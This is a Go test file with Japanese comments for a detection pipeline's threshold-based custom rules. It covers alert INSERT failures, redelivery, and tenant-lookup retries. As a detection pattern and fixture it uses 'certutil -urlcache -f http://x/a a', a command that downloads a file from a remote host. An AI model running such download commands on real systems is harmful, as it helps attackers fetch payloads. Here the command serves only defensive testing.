package detection

import (
	"context"
	"errors"
	"testing"
	"time"

	"github.com/jackc/pgx/v5/pgxpool"
)

// しきい値つきのユーザー定義ルールで INSERT が一時失敗したとき、再配信された
// イベントがもう一度しきい値に達すること（PR #2544 への指摘）。
//
// evaluateAt はしきい値に達した時点で窓を消す。畳みの鍵を戻すだけだと、再配信は
// 窓の 1 件目から数え直しになり、「一致なし」で Ack されてアラートが作られない。
func TestThresholdCustomRuleStillFiresOnRedeliveryAfterInsertFailure(t *testing.T) {
	pool, err := pgxpool.New(context.Background(), "postgres://u:p@127.0.0.1:1/none?connect_timeout=1")
	if err != nil {
		t.Fatal(err)
	}
	defer pool.Close()

	p := NewAlertPipeline(pool, nil)
	p.SetTenantResolver(func(context.Context, string) (string, error) { return testCustomTenant, nil })
	p.GetCustomRuleEvaluator().rules = []CustomRule{{
		ID:                "33333333-3333-3333-3333-333333333333",
		TenantID:          testCustomTenant,
		Name:              "A5 certutil three times",
		EventType:         "process",
		Conditions:        []CustomRuleCondition{{Field: "command_line", Operator: "contains", Value: "certutil -urlcache"}},
		ThresholdCount:    3,
		TimeWindowSeconds: 300,
		Severity:          7,
	}}
	const agent = "11111111-2222-3333-4444-666666666666"
	ev := func() []byte {
		return wireEnvelope(t, agent, "", time.Now(),
			processData(6100, 6000, `C:\Windows\System32\certutil.exe`, "certutil -urlcache -f http://x/a a"))
	}
	subject := "events." + agent + ".process"

	// しきい値の手前の 2 件は書き込みに進まない（DB に触れない）。
	for i := 0; i < 2; i++ {
		if got := p.handleEvent(context.Background(), subject, ev()); got != outcomeOK {
			t.Fatalf("%d 件目: handleEvent = %v, want outcomeOK", i+1, got)
		}
	}

	// 3 件目でしきい値に達するが、停止で INSERT が落ちる。
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	third := ev()
	if got := p.handleEvent(ctx, subject, third); got != outcomeRetry {
		t.Fatalf("3 件目: handleEvent = %v, want outcomeRetry", got)
	}

	// 同じイベントの再配信。もう一度しきい値に達して書き込みに進むこと
	// （ここでも INSERT は落ちるので outcomeRetry。窓が消えたままなら outcomeOK
	// —— 一致なしで Ack され、アラートは永久に作られない）。
	if got := p.handleEvent(ctx, subject, third); got != outcomeRetry {
		t.Fatalf("再配信: handleEvent = %v, want outcomeRetry —— しきい値の窓が消費されたまま戻っていない", got)
	}
}

// 保留した一致は、窓の時計とは別に再配信まで残ること（PR #2544 への 2 つ目の指摘）。
//
// 閾値 2・窓 60 秒で t=0 と t=59 が一致を作り、INSERT が落ちて 15 秒後（t=74）に
// 再配信される。消した窓を戻すだけだと t=0 は窓から外れて閾値に届かず、一致なしで
// Ack されていた。
func TestPendingThresholdMatchSurvivesTheWindowDuringRetry(t *testing.T) {
	e := NewCustomRuleEvaluator()
	e.rules = []CustomRule{{
		ID: "r", TenantID: testCustomTenant, Name: "r", EventType: "process",
		Conditions:     []CustomRuleCondition{{Field: "command_line", Operator: "contains", Value: "x"}},
		ThresholdCount: 2, TimeWindowSeconds: 60,
	}}
	ev := map[string]interface{}{"type": "process", "agent_id": "a", "command_line": "x"}
	t0 := time.Now()
	if n := len(e.evaluateKeyedAt(ev, testCustomTenant, t0, "e1")); n != 0 {
		t.Fatalf("1 件目で発報した: %d", n)
	}
	m := e.evaluateKeyedAt(ev, testCustomTenant, t0.Add(59*time.Second), "e2")
	if len(m) != 1 || m[0].Count != 2 {
		t.Fatalf("2 件目で発報しない: %+v", m)
	}
	e.ReleaseMatch(m[0]) // INSERT が落ちた

	// 15 秒後に同じイベント（e2）が再配信される。t=0 はもう窓の外。
	again := e.evaluateKeyedAt(ev, testCustomTenant, t0.Add(74*time.Second), "e2")
	if len(again) != 1 || again[0].Count != 2 {
		t.Fatalf("再配信で一致が返らない: %+v —— 書けなかったアラートが一致なしで Ack される", again)
	}

	// 保留は 1 度で消える。同じイベントがもう一度来ても、窓は数え直し（1 件）で鳴らない。
	if n := len(e.evaluateKeyedAt(ev, testCustomTenant, t0.Add(75*time.Second), "e2")); n != 0 {
		t.Errorf("保留した一致が 2 度返った")
	}
	// 窓は戻していないので、別のイベントで以前の該当が 2 度数えられることもない。
	e2 := NewCustomRuleEvaluator()
	e2.rules = e.rules
	e2.evaluateKeyedAt(ev, testCustomTenant, t0, "e1")
	m2 := e2.evaluateKeyedAt(ev, testCustomTenant, t0.Add(time.Second), "e2")
	e2.ReleaseMatch(m2[0])
	if n := len(e2.evaluateKeyedAt(ev, testCustomTenant, t0.Add(2*time.Second), "e3")); n != 0 {
		t.Errorf("保留の後、別のイベント 1 件で閾値 2 のルールが鳴った（以前の該当を 2 度数えている）")
	}

	// 鍵の無い評価（EvaluateEvent）と閾値 1 のルールは保留しない。
	e.ReleaseMatch(CustomRuleMatch{Rule: CustomRule{ThresholdCount: 1}, Count: 1})
	if len(e.pending) != 0 {
		t.Errorf("保留が残っている: %d", len(e.pending))
	}
}

// 端末のテナントを引けなかった（DB 障害・停止で ctx が切れた）イベントは、ユーザー定義
// ルールを当てないまま Ack してはいけない。再配信させること（B10 と A5 の合流）。
//
// B10（#2552）はテナントを引けないとき "" を返し、どのルールも当てない。それ自体は
// 正しい（他社のルールを鳴らさない）が、A5 の前は handleEvent の結果が「一致なし」と
// 区別できず Ack され、DB が戻ってもそのイベントのルールは二度と評価されなかった。
func TestTenantLookupFailureIsRetriedNotAcked(t *testing.T) {
	p := NewAlertPipeline(nil, nil)
	p.SetTenantResolver(func(context.Context, string) (string, error) {
		return "", errors.New("failed to connect to `host=db`: dial tcp: connection refused")
	})
	p.GetCustomRuleEvaluator().rules = []CustomRule{{
		ID: "r", TenantID: testCustomTenant, Name: "r", EventType: "process",
		Conditions:     []CustomRuleCondition{{Field: "command_line", Operator: "contains", Value: "certutil -urlcache"}},
		ThresholdCount: 1,
	}}
	ev := wireEnvelope(t, "11111111-2222-3333-4444-777777777777", "", time.Now(),
		processData(6100, 6000, `C:\Windows\System32\certutil.exe`, "certutil -urlcache -f http://x/a a"))
	if got := p.handleEvent(context.Background(), "events.x.process", ev); got != outcomeRetry {
		t.Errorf("handleEvent = %v, want outcomeRetry —— テナントを引けないまま Ack され、ルールの一致が失われる", got)
	}

	// 端末が無い（引き手が "" と nil を返す）は誤りではない。どのルールも当てずに Ack。
	p.SetTenantResolver(func(context.Context, string) (string, error) { return "", nil })
	if got := p.handleEvent(context.Background(), "events.x.process", ev); got != outcomeOK {
		t.Errorf("端末が無いとき handleEvent = %v, want outcomeOK", got)
	}
}
